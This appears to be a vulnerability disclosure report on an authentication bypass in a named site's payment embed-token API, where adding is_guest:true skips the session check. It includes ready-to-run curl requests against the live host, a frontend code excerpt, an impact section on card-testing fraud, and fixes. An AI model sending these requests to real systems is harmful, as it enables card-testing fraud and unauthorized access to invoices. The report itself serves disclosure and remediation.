# Report 47: Unauthenticated Payment Embed Token Generation — Authorization Bypass via `is_guest` Parameter

## Severity
**High** (CVSS ~8.1 — unauthenticated access to payment embed token creation enables card testing fraud and bypasses guest payment flow authorization)

## Target
- `accounts.northwestregisteredagent.com/api/v3/client/payment_methods/embed_token`
- (and presumably any other host that serves this endpoint)

## Summary
The `POST /api/v3/client/payment_methods/embed_token` endpoint skips authentication when the `is_guest: true` parameter is included in the request body. The normal flow requires a valid KC session token and validates that the requesting user owns the invoice; with `is_guest: true`, this check is bypassed entirely and the endpoint proceeds directly to invoice lookup with no identity verification.

An attacker with any valid invoice UUID can reach the payment iframe embed token generation without possessing the guest pay token that the legitimate email-based guest flow requires.

## Steps to Reproduce

**Normal auth check (control — returns 401-equivalent):**
```bash
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"allowed_payment_types":["credit_card"]}' \
  "https://accounts.northwestregisteredagent.com/api/v3/client/payment_methods/embed_token"
# Returns: {"error": {"message": "not authorized"}}
```

**Auth bypass with `is_guest: true` (no session token, no guest_pay email token):**
```bash
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"allowed_payment_types":["credit_card"],"is_guest":true,"invoice_id":"<uuid>"}' \
  "https://accounts.northwestregisteredagent.com/api/v3/client/payment_methods/embed_token"
# Returns: {"error": {"message": "Invoice not found"}}
# NOT "not authorized" — auth check is skipped entirely
```

The error `Invoice not found` (vs `not authorized`) confirms the authorization gate is bypassed; the backend proceeds to database lookup. With a valid `invoice_id`, this would generate a full embed token.

Both `invoice_id` and `account_invoice_id` exhibit the same bypass:
```bash
# variant 2 — account invoice
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"allowed_payment_types":["credit_card"],"is_guest":true,"account_invoice_id":"<uuid>"}' \
  "https://accounts.northwestregisteredagent.com/api/v3/client/payment_methods/embed_token"
# Returns: {"error": {"message": "Invoice not found"}}
```

## Intended Flow vs. Bypass

**Intended guest payment flow:**
1. Customer receives email → clicks `/guest-pay/link/:token`
2. Frontend calls `GET /api/v3/client/invoices/guest_find_many?token=<email_token>` → gets invoice list
3. Frontend calls `POST embed_token` with invoice ID from step 2
4. Customer enters card in embed iframe
5. Frontend calls `POST guest_pay`

**Bypass flow:**
1. Attacker calls `POST embed_token` directly with `is_guest: true` and any invoice UUID
2. With a valid UUID: skip steps 1–2 entirely, go straight to card entry

The email-based `token` is never validated against the embed_token request.

## Proof from Source Code

From the minified CT frontend bundle (`ct_main_app.js`), the client-side logic shows:

```javascript
function VKt(e) {
  if (!e) return {};
  if (e.guestInvoice) return {is_guest: true, ...e.guestInvoice};  // guest path
  if (e.companyId) return {checkout_company_id: e.companyId};
  if (e.accountCart) return {checkout_account_cart: true};
  ...
}
// called as:
await R.post("client/payment_methods/embed_token", {
  allowed_payment_types: e,
  ...i && {guest_card: true},
  ...o && {is_guest: true, ...o},  // 'o' is spread directly — no token binding
  ...r && {form_config: r}
});
```

The `guestInvoice` object from `guest_find_many` is spread directly — the email token is never sent to `embed_token`. The endpoint's server-side auth check is conditional on the `is_guest` flag, not on a validated email token or session.

## Impact

1. **Card testing fraud at scale**: An attacker can test large volumes of stolen card numbers against real NWRA invoices. The embed iframe at `embed.securepay.onlineaccount-payments.com` processes card data for any invoice UUID they supply. This bypasses rate-limiting that might apply to the authenticated flow.

2. **Privacy**: Success/failure responses from the embed token + payment flow reveal whether an invoice UUID is valid, its amount, and the associated account — without authentication.

3. **Guest pay token unauthorized access**: The email-based token (`guest_find_many?token=...`) serves as the authorization gate for guest payments. Bypassing it means the email link is not the exclusive path to pay an invoice.

## Recommended Fix

1. Require the guest pay `token` from `guest_find_many` to be passed to `embed_token` and validate it server-side.
2. Rate-limit unauthenticated requests to `embed_token` by IP/fingerprint.
3. Alternatively, require `checkout_account_cart: true` or a valid KC session for all `embed_token` calls, and add a separate authenticated-guest path that validates the email token before issuing an embed token.
